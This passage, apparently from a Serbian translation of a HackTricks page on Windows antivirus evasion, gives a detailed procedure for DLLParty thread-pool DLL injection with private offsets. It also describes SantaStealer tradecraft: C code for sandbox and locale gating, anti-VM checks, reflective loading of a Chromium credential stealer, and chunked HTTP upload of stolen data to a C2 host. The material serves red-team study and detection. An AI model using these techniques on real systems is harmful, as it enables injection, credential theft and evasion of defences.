Dostavljena implementacija je specifična za x64: menja `CONTEXT.Rip`, a ugrađeni korisni teret je x64 šel-kod. `rawData` počinje markerom od 25 bajtova, pa izvršni bajtovi počinju na heksadecimalnom pomeraju `0x19`. Pri zameni korisnog tereta sačuvajte taj raspored ili istovremeno ažurirajte marker, vektor za pretragu, veličinu niza i pomeraj za izvršavanje. Komentari u izvornom kodu navode i `0x0A`, `0x0D` i `0x1A` kao zabranjene znakove. Ovaj postupak ne menja token ni privilegije deteta.<sup>[[41]](#references)</sup>

Za male izvorne pomoćne programe i načine kompajliranja korisnog tereta pogledajte [Windows C korisni tereti](windows-local-privilege-escalation/windows-c-payloads.md).

## <span class="translation-source-anchor" id="dll-injection-putem-callback-a-thread-pool-a-bez-shellcode-a-dllparty"></span><span class="translation-source-anchor" id="thread-pool-callback-dll-injection-without-shellcode-dllparty"></span>DLL injektovanje pomoću povratnog poziva u bazenu niti, bez šel-koda (DLLParty)

DLLParty prilagođava PoolParty pristup injektovanju pomoću bazena niti kako bi postojeći radnik ciljnog procesa pozvao `LoadLibraryA`, umesto da izvršava injektirani povratni stub. Njegov mehanizam za pokretanje je dovršetak `TP_DIRECT` koji se stavlja u red čekanja na I/O portu za dovršavanje bazena ciljnog procesa. Ovim se ne zaobilaze dozvole procesa: PoC poziva `OpenProcess(PROCESS_ALL_ACCESS)` i zahteva ciljnu memoriju sa dozvolom čitanja i pisanja, kao i rukovaoce fabrike radnika i porta za dovršavanje koji se mogu duplirati.<sup>[[46]](#references)[[47]](#references)</sup>

U Windows x64 okruženju, radnik prosleđuje pokazivač na `TP_CALLBACK_INSTANCE` smešten na steku u registru `RCX`, kao prvi argument povratnog poziva. `LoadLibraryA` tumači taj isti pokazivač kao `LPCSTR`. Na testiranoj putanji, `TppWorkerThread` formira pokazivač na adresi `RSP+0x178`, dok se prvo uobičajeno upisivanje u taj objekat obavlja na adresi `RSP+0x1d0`. Zato putanja DLL-a završena nulom, koja staje u ovaj prefiks od 0x58 bajtova, može da zauzme početak instance, a da ne bude prepisana pre pokretanja. Ovo zapažanje važi za konkretnu verziju i nije dokumentovana garancija Windows ABI-ja.<sup>[[46]](#references)[[47]](#references)</sup>

Referentni postupak je sledeći:<sup>[[46]](#references)[[47]](#references)</sup>

1. Nabrojte rukovaoce ciljnog procesa pomoću funkcije `NtQuerySystemInformation(SystemHandleInformation)` i identifikujte `TpWorkerFactory` upitom za tipove objekata. Duplirajte rukovalac fabrike radnika i upitajte `WorkerFactoryBasicInformation`; `StartParameter` daje udaljeni `TP_POOL`. Preskočite fabrike za koje važi `TotalWorkerCount == 0`.
2. Pročitajte `TP_POOL.CompletionPort` i prođite kroz privatnu listu radnika u skupu. U testiranoj verziji Windowsa 10 19045 x64 (`ntdll.dll 10.0.19041.4842`), glava se nalazi na adresi `pool+0x60`; svaka veza je na adresi `worker+0x10`, pa je slot instance povratnog poziva na adresi `worker+0x38` jednak adresi `link+0x28`. PoC proverava poravnanje pokazivača, uzajamnost veza, vlasništvo nad skupom, ID-jeve niti različite od nule, ponovljene čvorove i stabilnu glavu liste.
3. Upišite putanju DLL-a u **svaki** pronađeni slot radnika jer bilo koji radnik može preuzeti stavljeni u red dovršetak. Postavite `TP_DIRECT` sa `Callback = LoadLibraryA` u upisivu memoriju ciljnog procesa. PoC koristi `last_slot-0x500` na steku radnika umesto `VirtualAllocEx`; taj pomak je eksperimentalan i ne sme da se preklapa sa aktivnim podacima steka.
4. Duplirajte ručicu ciljnog porta za dovršetak i pozovite `ZwSetIoCompletion(port, remote_direct, 0, 0, 0)`. Adresa udaljenog `TP_DIRECT` predstavlja ključ dovršetka. Postojeći radnik zatim poziva `LoadLibraryA` koristeći pokazivač instance povratnog poziva koji je prepisan, učitavajući DLL kojem ciljni proces već može da pristupi.

PoC prima PID ciljnog procesa (`DLLParty.exe <target_pid>`) i koristi čvrsto zadatu putanju DLL-a u `DLLParty.cpp`; pre pravljenja x64 izvršne datoteke podesite putanju kojoj ciljni proces može da pristupi. Takođe koristi adresu `LoadLibraryA` iz sopstvenog procesa kao udaljeni povratni poziv, pa pretpostavlja da je ta adresa važeća u ciljnom procesu. Kod ne proverava dužinu putanje u odnosu na prefiks od 0x58 bajtova niti da li je obilazak radnika pronašao slot pre indeksiranja poslednjeg elementa. Ponovo proverite privatne pomake, raspored steka i upisivi prostor za ciljnu verziju. Izostavljanje `CreateRemoteThreadEx`, šel-koda i `VirtualAllocEx` ne uklanja upisivanje između procesa niti telemetriju učitavanja DLL-ova.<sup>[[46]](#references)[[47]](#references)</sup>

## <span class="translation-source-anchor" id="taktike-santastealer-a-za-izbegavanje-bez-datoteka-i-krađu-kredencijala"></span><span class="translation-source-anchor" id="santastealer-tradecraft-for-fileless-evasion-and-credential-theft"></span>Tehnike SantaStealer-a za izbegavanje detekcije bez datoteka i krađu akreditiva

SantaStealer (poznat i kao BluelineStealer) pokazuje kako savremeni kradljivci informacija u jednom toku rada objedinjuju zaobilaženje antivirusne zaštite, izbegavanje analize i pristup akreditivima.<sup>[[24]](#references)</sup>

### <span class="translation-source-anchor" id="provera-rasporeda-tastature-i-odlaganje-u-sandbox-u"></span><span class="translation-source-anchor" id="keyboard-layout-gating--sandbox-delay"></span>Ograničavanje po rasporedu tastature i odlaganje u sandboxu

- Zastavica konfiguracije (`anti_cis`) nabraja instalirane rasporede tastature pomoću funkcije `GetKeyboardLayoutList`. Ako pronađe ćirilični raspored, uzorak pravi prazan marker `CIS` i prekida rad pre pokretanja kradljivaca, čime osigurava da se nikada ne aktivira u isključenim lokalizacijama, a pritom ostavlja artefakt za lov na pretnje.

```c
HKL layouts[64];
int count = GetKeyboardLayoutList(64, layouts);
for (int i = 0; i < count; i++) {
    LANGID lang = PRIMARYLANGID(HIWORD((ULONG_PTR)layouts[i]));
    if (lang == LANG_RUSSIAN) {
        CreateFileA("CIS", GENERIC_WRITE, 0, NULL, CREATE_ALWAYS, 0, NULL);
        ExitProcess(0);
    }
}
Sleep(exec_delay_seconds * 1000); // config-controlled delay to outlive sandboxes
```

### <span class="translation-source-anchor" id="slojevita-logika-check_antivm"></span><span class="translation-source-anchor" id="layered-check_antivm-logic"></span>Višeslojna logika `check_antivm`

- Varijanta A prolazi kroz listu procesa, hešira svaki naziv prilagođenom tekućom kontrolnom sumom i poredi je sa ugrađenim listama blokiranih programa za debagere/sandbox okruženja; ponavlja kontrolnu sumu nad imenom računara i proverava radne direktorijume kao što je `C:\analysis`.
- Varijanta B proverava svojstva sistema (minimalan broj procesa, nedavno vreme pokretanja), poziva `OpenServiceA("VBoxGuest")` da bi otkrila dodatke za VirtualBox i vrši vremenske provere oko pauza kako bi otkrila izvršavanje korak po korak. Svaki pogodak prekida rad pre pokretanja modula.

### <span class="translation-source-anchor" id="fileless-pomoćni-program--dvostruko-chacha20-reflektivno-učitavanje"></span><span class="translation-source-anchor" id="fileless-helper--double-chacha20-reflective-loading"></span>Pomoćni modul bez datoteke i dvostruko reflektivno učitavanje ChaCha20 algoritmom

- Primarni DLL/EXE sadrži pomoćni modul za Chromium koji krade akreditive; on se ili zapisuje na disk ili ručno mapira u memoriju. U režimu bez datoteka samostalno razrešava uvoze i relokacije, pa se ne zapisuju nikakvi artefakti pomoćnog modula.
- Taj pomoćni modul čuva DLL drugog stepena, dvaput šifrovan ChaCha20 algoritmom (dva ključa od 32 bajta i dva nonce-a od 12 bajtova). Posle oba prolaza reflektivno učitava blob (bez funkcije `LoadLibrary`) i poziva izvozne funkcije `ChromeElevator_Initialize/ProcessAllBrowsers/Cleanup`, izvedene iz [ChromElevator](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption).<sup>[[25]](#references)</sup>
- Rutine ChromElevator koriste reflektivno pražnjenje procesa putem direktnih sistemskih poziva da bi ubacile kod u aktivni Chromium pregledač, nasledile ključeve šifrovanja AppBound i dešifrovale lozinke, kolačiće i podatke o kreditnim karticama direktno iz SQLite baza uprkos ojačanoj zaštiti ABE.


### <span class="translation-source-anchor" id="modularno-prikupljanje-u-memoriji-i-http-exfil-u-segmentima"></span><span class="translation-source-anchor" id="modular-in-memory-collection--chunked-http-exfil"></span>Modularno prikupljanje u memoriji i eksfiltracija putem HTTP-a u delovima

- `create_memory_based_log` prolazi kroz globalnu tabelu pokazivača na funkcije `memory_generators` i pokreće po jednu nit za svaki omogućen modul (Telegram, Discord, Steam, snimci ekrana, dokumenti, proširenja pregledača itd.). Svaka nit upisuje rezultate u deljene baferе i prijavljuje broj datoteka nakon čekanja na niti od približno 45 sekundi.
- Po završetku, sve se ZIP-uje pomoću statički povezane biblioteke `miniz` u datoteku `%TEMP%\\Log.zip`. `ThreadPayload1` zatim čeka 15 sekundi i šalje arhivu u delovima od 10 MB putem HTTP POST zahteva na `http://<C2>:6767/upload`, uz lažiranje graničnika `multipart/form-data` pregledača (`----WebKitFormBoundary***`). Svaki deo dodaje `User-Agent: upload`, `auth: <build_id>`, opciono `w: <campaign_tag>`, a poslednji deo dodaje `complete: true` kako bi C2 znao da je ponovno sastavljanje završeno.

## <span class="translation-source-anchor" id="литература"></span><span class="translation-source-anchor" id="references"></span>Literatura

- [1] [Napredne tehnike izbegavanja: precizno gaženje modula](https://medium.com/@toneillcodes/advanced-evasion-tradecraft-precision-module-stomping-b51feb0978fe)
- [2] [toneillcodes/windows-process-injection](https://github.com/toneillcodes/windows-process-injection)
- [3] [Crystal Kit – блог](https://rastamouse.me/crystal-kit/)
- [4] [Kristalni komplet – GitHub](https://github.com/rasta-mouse/Crystal-Kit)
- [5] [Elastic – Stekovi poziva, nema više besplatnih prolaza za malver](https://www.elastic.co/security-labs/call-stacks-no-more-free-passes-for-malware)
- [6] [Crystal Palace – dokumentacija](https://tradecraftgarden.org/docs.html)
- [7] [simplehook – primer](https://tradecraftgarden.org/simplehook.html)
- [8] [stackcutting – primer](https://tradecraftgarden.org/stackcutting.html)
- [9] [Draugr – lažiranje steka poziva za PIC](https://github.com/NtDallas/Draugr)
- [10] [Unit42 – Novi lanac infekcije i zamagljivanje zasnovano na ConfuserEx-u za kradljivca DarkCloud](https://unit42.paloaltonetworks.com/new-darkcloud-stealer-infection-chain/)
- [11] [Synacktiv – Treba li verovati vašem modelu nultog poverenja? Zaobilaženje Zscaler provera bezbednosnog položaja](https://www.synacktiv.com/en/publications/should-you-trust-your-zero-trust-bypassing-zscaler-posture-checks.html)
- [12] [Check Point Research – Pre ToolShell-a: istraživanje prethodnih ransomware operacija grupe Storm-2603](https://research.checkpoint.com/2025/before-toolshell-exploring-storm-2603s-previous-ransomware-operations/)
- [13] [Hexacorn – DLL ForwardSideLoading: zloupotreba prosleđenih izvoza](https://www.hexacorn.com/blog/2025/08/19/dll-forwardsideloading/)
- [14] [Popis prosleđenih izvoza u Windowsu 11 (apis_fwd.txt)](https://hexacorn.com/d/apis_fwd.txt)
- [15] [Microsoft Learn – Redosled pretraživanja biblioteka dinamičkih veza](https://learn.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order)
- [16] [Microsoft Learn – Bezbednost procesa i prava pristupa](https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights)
- [17] [Microsoft – Referenca za EKU (MS-PPSEC)](https://learn.microsoft.com/openspecs/windows_protocols/ms-ppsec/651a90f3-e1f5-4087-8503-40d804429a88)
- [18] [Sysinternals – Nadgledanje procesa](https://learn.microsoft.com/sysinternals/downloads/procmon)
- [19] [Pokretač CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)
- [20] [Zero Salarium – Супротстављање EDR-овима уз подршку заштићеног процеса (PPL)](https://www.zerosalarium.com/2025/08/countering-edrs-with-backing-of-ppl-protection.html)
- [21] [Zero Salarium – Пробијање заштитне љуске програма Windows Defender техником преусмеравања фасцикли](https://www.zerosalarium.com/2025/09/Break-Protective-Shell-Windows-Defender-Folder-Redirect-Technique-Symlink.html)
- [22] [Microsoft – референца за команду mklink](https://learn.microsoft.com/windows-server/administration/windows-commands/mklink)
- [23] [Check Point Research – Иза чисте завесе: од RAT-а, преко алата за прављење, до програмера](https://research.checkpoint.com/2025/under-the-pure-curtain-from-rat-to-builder-to-coder/)
- [24] [Rapid7 – SantaStealer стиже у град: нови, амбициозни крадљивац информација](https://www.rapid7.com/blog/post/tr-santastealer-is-coming-to-town-a-new-ambitious-infostealer-advertised-on-underground-forums)
- [25] [ChromElevator – дешифровање шифровања Chrome-а везаног за апликацију](https://github.com/xaitax/Chrome-App-Bound-Encryption-Decryption)
- [26] [Check Point Research – GachiLoader: сузбијање злонамерног софтвера Node.js помоћу праћења API-ја](https://research.checkpoint.com/2025/gachiloader-node-js-malware-with-api-tracing/)
- [27] [Успавана лепотица: успављивање Adaptix-а помоћу Crystal Palace-а](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty/)
- [28] [SensePost – тровање параметара процеса](https://sensepost.com/blog/2026/process-parameter-poisoning/)
- [29] [Orange sajber odbrana – p3-loader](https://github.com/Orange-Cyberdefense/p3-loader)
- [30] [Успавана лепотица II: CFG, CET и лажно представљање стека](https://maorsabag.github.io/posts/adaptix-stealthpalace/sleeping-beauty-ii)
- [31] [Замагљивање Ekko стања спавања](https://github.com/Cracked5pider/Ekko)
- [32] [SysWhispers4 – GitHub](https://github.com/JoasASantos/SysWhispers4)
- [33] [blog.xpnsec.com - Скривање Dotnet ETW-а](https://blog.xpnsec.com/hiding-your-dotnet-etw)
- [34] [repnz/etw-providers-docs](https://github.com/repnz/etw-providers-docs)
- [35] [trustedsec.com - Злоупотреба удаљене радне површине Chrome-а у операцијама црвеног тима: практични водич](https://trustedsec.com/blog/abusing-chrome-remote-desktop-on-red-team-operations-a-practical-guide)
- [36] [Check Point Research - BTR Reforged: претварање управљачког програма за санацију програма Defender у примитиву за операције у језгру](https://research.checkpoint.com/2026/btr-reforged-weaponizing-defenders-remediation-driver-as-a-kernel-operation-primitive/)
- [37] [Izvoz-GUY - BTR_CLI](https://github.com/Dump-GUY/BTR_CLI)
- [38] [Пратећи код за Function Peekaboo компаније MDSec](https://github.com/mdsecactivebreach/functionpeekaboo)
- [39] [MDSec - Function Peekaboo: прављење функција које саме себе маскирају помоћу LLVM-а](https://mdsec.co.uk/2025/10/function-peekaboo-crafting-self-masking-functions-using-llvm/)
- [40] [Microsoftova dokumentacija – VirtualProtect](https://learn.microsoft.com/en-us/windows/win32/api/memoryapi/nf-memoryapi-virtualprotect)
- [41] [TwoSevenOneT - изворни код за InjectSetConsole](https://github.com/TwoSevenOneT/InjectSetConsole)
- [42] [Microsoft Learn - функција CreatePipe](https://learn.microsoft.com/en-us/windows/win32/api/namedpipeapi/nf-namedpipeapi-createpipe)
- [43] [Microsoft Learn - Креирање подређеног процеса са преусмереним улазом и излазом](https://learn.microsoft.com/en-us/windows/win32/procthread/creating-a-child-process-with-redirected-input-and-output)
- [44] [Praetorian - GhostPack Necromancy: إعادة تشكيل أدوات C# باستخدام WasmForge](https://praetorian.com/blog/wasmforge-csharp-ghostpack-edr-evasion)
- [45] [WasmForge - تجميع مشاريع C# / .NET](https://github.com/praetorian-inc/wasmforge/blob/main/docs/CSHARP.md)
- [46] [إثبات مفهوم DLLParty ومصدره](https://github.com/epersic/DLLParty)
- [47] [DLLParty — إساءة استخدام مكونات التجميع الداخلي لمؤشرات الترابط لحقن DLL دون شيفرة صدفة](https://medium.com/@persic.eno/dllparty-abusing-thread-pool-internals-for-shellcodeless-dll-injection-7c84106f7745)
- [48] [مجموعة بيانات قياس الأداء EMBER2024 وأدوات thrember](https://github.com/FutureComputing4AI/EMBER2024)
- [49] [استخدام EMBER2024 لتقييم أدوات اختراق فرق الاختبار الأمني](https://mez0.cc/posts/evaluating-implants-with-ember/)
- [50] [عمليات MSec – التهرب من عمليات الكشف القائمة على التعلم الآلي](https://msecops.de/blog/posts/ml-evasion/)
- [51] [Kaspersky Securelist – إطار تحميل .NET قائم على XAML باسم NetamLoader](https://securelist.com/netamloader/121676)
- [52] [Microsoft Learn – تعداد AMSI_RESULT](https://learn.microsoft.com/en-us/windows/win32/api/amsi/ne-amsi-amsi_result)
- [53] [Microsoft Learn – طريقة IAntimalware::Scan](https://learn.microsoft.com/en-us/windows/win32/api/amsi/nf-amsi-iantimalware-scan)
- [54] [Zscaler ThreatLabz - تحليل تقني لـ 2CLoader](https://zscaler.com/blogs/security-research/2cloader-new-malware-loader-delivering-vidar-and-remus)
- [55] [نظرة عامة على tprtdll-Injection وجرد الصادرات](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/README.md)
- [56] [إثبات مفهوم الحقن الذاتي Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_self.cpp)
- [57] [إثبات مفهوم الحقن بين العمليات Trusted-twin](https://github.com/ivancabrera02/tprtdll-Injection/blob/main/trustedtwin_cross.cpp)

{{#include ../banners/hacktricks-training.md}}
